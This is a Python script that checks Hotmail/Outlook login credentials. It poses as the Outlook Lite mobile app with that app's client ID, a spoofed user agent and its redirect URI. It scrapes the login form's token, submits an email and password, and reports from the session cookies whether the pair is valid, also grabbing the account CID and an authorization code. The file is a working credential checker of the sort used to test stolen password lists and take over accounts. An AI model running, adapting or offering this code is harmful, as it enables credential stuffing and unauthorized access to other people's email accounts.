#!/usr/bin/env python3
import sys
import requests
import urllib.parse
import json
import re

def check_hotmail(email, password):
    """Check Hotmail/Outlook credentials, returns JSON result"""
    try:
        headers_auth = {
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
            "X-Requested-With": "com.microsoft.outlooklite",
        }
        params = {
            "client_info": "1", "haschrome": "1", "login_hint": email, "mkt": "en",
            "response_type": "code", "client_id": "e9b154d0-7658-433b-bb25-6b8e0a8a7c59",
            "scope": "profile openid offline_access https://outlook.office.com/M365.Access",
            "redirect_uri": "msauth://com.microsoft.outlooklite/fcg80qvoM1YMKJZibjBwQcDfOno%3D"
        }
        url_auth = f"https://login.microsoftonline.com/consumers/oauth2/v2.0/authorize?{urllib.parse.urlencode(params)}"
        
        res_auth = requests.get(url_auth, headers=headers_auth, timeout=15)
        cok = res_auth.cookies.get_dict()
        
        # Parse urlPost and PPFT using regex (handles escaped quotes)
        urlpost_match = re.search(r'urlPost":"([^"]+)"', res_auth.text)
        ppft_match = re.search(r'value=\\"([^\\]+)\\"', res_auth.text)
        
        if not urlpost_match or not ppft_match:
            return json.dumps({"status": "error", "message": "Failed to parse auth page"})
        
        host = urlpost_match.group(1)
        ppft = ppft_match.group(1)
        
        ad_url = res_auth.url.split('haschrome=1')[0]

        payload = {
            "i13": "1", "login": email, "loginfmt": email, "type": "11",
            "LoginOptions": "1", "passwd": password, "PPFT": ppft, "PPSX": "PassportR",
            "i19": "9960"
        }
        headers_login = {
            "Content-Type": "application/x-www-form-urlencoded",
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
            "Referer": f"{ad_url}haschrome=1",
            "Cookie": f"MSPRequ={cok.get('MSPRequ')};uaid={cok.get('uaid')}; RefreshTokenSso={cok.get('RefreshTokenSso')}; MSPOK={cok.get('MSPOK')}; OParams={cok.get('OParams')};"
        }
        
        res_login = requests.post(host, data=payload, headers=headers_login, allow_redirects=False, timeout=15)
        login_cookies = res_login.cookies.get_dict()
        
        if any(key in login_cookies for key in ["JSH", "JSHP", "ANON", "WLSSC"]):
            # Valid - get more info
            auth_code = ""
            cid = login_cookies.get('MSPCID', '').upper()
            try:
                location = res_login.headers.get('Location', '')
                if 'code=' in location:
                    auth_code = location.split('code=')[1].split('&')[0]
            except:
                pass
            
            return json.dumps({
                "status": "valid",
                "email": email,
                "cid": cid,
                "auth_code": auth_code[:50] + "..." if len(auth_code) > 50 else auth_code
            })
        else:
            return json.dumps({"status": "invalid", "email": email})
            
    except requests.exceptions.Timeout:
        return json.dumps({"status": "error", "message": "timeout"})
    except Exception as e:
        return json.dumps({"status": "error", "message": str(e)})

if __name__ == "__main__":
    if len(sys.argv) != 3:
        print(json.dumps({"status": "error", "message": "Usage: hotmail_check.py email password"}))
        sys.exit(1)
    
    email = sys.argv[1]
    password = sys.argv[2]
    print(check_hotmail(email, password))
